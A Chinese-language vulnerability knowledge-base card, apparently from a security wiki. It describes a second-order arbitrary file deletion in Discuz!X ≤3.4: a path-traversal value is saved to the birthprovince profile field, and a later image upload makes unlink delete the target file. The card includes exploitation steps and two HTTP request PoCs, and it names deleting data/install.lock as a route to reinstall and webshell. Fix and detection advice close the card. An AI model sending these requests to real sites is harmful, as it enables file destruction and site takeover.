---
id: web-generic-file-inclusion-discuz-birthprovince-profile-unlink-delete
title: Discuz!X ≤3.4 前台任意文件删除：出生地资料字段存 ../ 路径入库，再上传同字段图片触发 unlink
type: scenario
domain: web
path: web/generic/file-inclusion
technique: discuz-profile-field-unlink-arbitrary-delete
tags:
- php
- discuz
- arbitrary-file-delete
- second-order
- path-traversal
- unlink
- cms
cve: []
affected_versions: Discuz!X ≤ 3.4（原文明确，2017-09-29 官方修复）
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1199
  verified_at: '2026-12-14T00:54:04+08:00'
  notes: 已对照原文及全部17张图片核对；资料页出生地路径、真实姓名字段实为birthprovince文件上传、删除前后ls对比、官方修复diff均与卡片一致；affected_versions按原文2017-09-29修复填写
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-discuz-birthprovince-profile-unlink-delete/
draft: false
kb_aliases:
- Discuz 前台任意文件删除
- birthprovince 文件删除
- 资料字段二次 unlink
- 先入库后删除 Discuz
- Discuz X3.4 删除 install.lock
---

## 一句话结论

Discuz!X ≤3.4 的个人资料表单把「出生地」等字段直接入库、不做路径校验；普通登录用户先把该字段改成 `../../../目标文件`，再向同一资料页上传一张图片，上传处理中的 `@unlink(getglobal('setting/attachdir').'./profile/'.$space[$key])` 会用数据库里的旧值拼路径删除文件，形成前台任意文件删除（可进一步删 `data/install.lock` 配合重装 getshell）。

## 原理

- **路由**：`home.php?mod=spacecp&ac=profile&op=base` 经 `libfile()` 依次加载 `source/module/home/home_spacecp.php` 与 `source/include/spacecp/spacecp_profile.php`；保存表单走 `submitcheck('profilesubmit')`。
- **字段可控且不校验路径**：`birthprovince` 等资料字段来自 `$_POST`，原逻辑仅按资料设置处理，值原样入库；实测把「出生地」提交为 `../../../testfile.txt` 后，页面直接显示该字符串，说明没有路径/字符过滤。
- **删除发生在上传分支**：当请求带 `$_FILES` 时，代码对每个上传字段 `$key` 执行：
  `@unlink(getglobal('setting/attachdir').'./profile/'.$space[$key]);`
  其中 `$space` 是 `getuserbyuid($_G['uid'])` 从数据库读出的用户资料，`$space['birthprovince']` 就是此前注入的 `../../../testfile.txt`。上传成功（`!$upload->error()`）后即用旧值拼出穿越路径删除任意可写文件，随后才把新附件写回字段。
- **二次性**：删除用的不是当前请求里的值，而是数据库中的旧值——先保存恶意路径、再触发上传删除，两步分离；这也解释了修复方式是直接删掉几处 unlink 语句（补校验之外的暴力修法）。
- **影响面**：Web 进程可写的任意文件都能删，典型目标是 `data/install.lock`（配合 install 目录重装写配置）与其它站点配置文件。

## 触发条件

- 目标为 Discuz!X ≤3.4（2017-09-29 之前版本）。
- 攻击者拥有一个可登录的普通用户账号。
- 目标资料字段中有 formtype 为 file 的上传项（默认「真实姓名」即映射到 `birthprovince` 文件上传）。
- 目标文件对 Web 进程用户可写（如 `data/install.lock`、缓存、其它应用配置）。

## 利用步骤

1. 登录后访问 `home.php?mod=spacecp&ac=profile&op=base`，抓取表单中的 `formhash`。
2. POST `birthprovince=../../../目标文件&profilesubmit=1&formhash=<formhash>`，把穿越路径写入资料（页面出生地会显示该路径）。
3. 在同一资料页构造 multipart 上传（字段名同为 `birthprovince`，带 `profilesubmit` 与 `formhash`），上传任意图片。
4. 上传处理时 `unlink` 用数据库旧值删除目标文件；用 `ls`/访问验证文件消失。
5. 若目标是 `data/install.lock`，随后访问 `install/index.php` 走重装流程（见关联卡）。

## PoC

```http
POST /home.php?mod=spacecp&ac=profile&op=base HTTP/1.1
Content-Type: application/x-www-form-urlencoded

birthprovince=../../../testfile.txt&profilesubmit=1&formhash=<formhash>
```

```http
POST /home.php?mod=spacecp&ac=profile&op=base HTTP/1.1
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="formhash"

<formhash>
------x
Content-Disposition: form-data; name="profilesubmit"

1
------x
Content-Disposition: form-data; name="birthprovince"; filename="pic.png"
Content-Type: image/png

<PNG bytes>
------x--
```

说明：第二步上传成功后，`../../../testfile.txt`（相对 `data/attachment/./profile/`）被删除；原文实测删除前后 `ls | grep test` 对比可见文件消失。仅限授权环境。

## 变体与关联

- [[web-generic-file-inclusion-discuz-admin-replybgnew-unlink-delete]]：同版本的**后台**任意文件删除（版块编辑 `replybgnew` 参数直拼 unlink），入口与权限不同。
- [[web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection]]：删除 `data/install.lock` 后重装，数据表前缀注入 `config_ucenter.php` 写 webshell，是本卡的典型提权后续。
- [[web-generic-file-inclusion-cms-image-url-second-order-unlink-delete]]、[[web-generic-file-inclusion-eyoucms-user-avatar-filename-second-order-unlink]]：其它 CMS 的「先入库后 unlink」二次删除模式，可对比入口差异。
- 变体：资料中其它可入库字符串字段（如自定义资料项）只要会被拼进 unlink 路径均可利用；穿越深度按 `attachdir` 与目标位置调整。
- 边界：修复后 unlink 语句被删除/加校验；Web 进程无写权限的文件无法删除；部分部署把附件目录放在 Web 根外不影响删除能力（路径可穿越）。

## 检测与防御

- **修复**：unlink 前对 `$space[$key]` 做 `basename()`/白名单校验并拼在固定附件目录内，或像官方修复一样移除这些 unlink 调用。
- **加固**：资料字段入库前校验（禁止 `../`、绝对路径）；附件目录与配置/安装文件分离，Web 进程最小权限。
- **检测**：资料字段中出现 `../`、绝对路径等异常值；上传请求伴随对 `data/install.lock`、配置文件等非附件路径的删除；Web 进程对敏感路径的 unlink 审计。
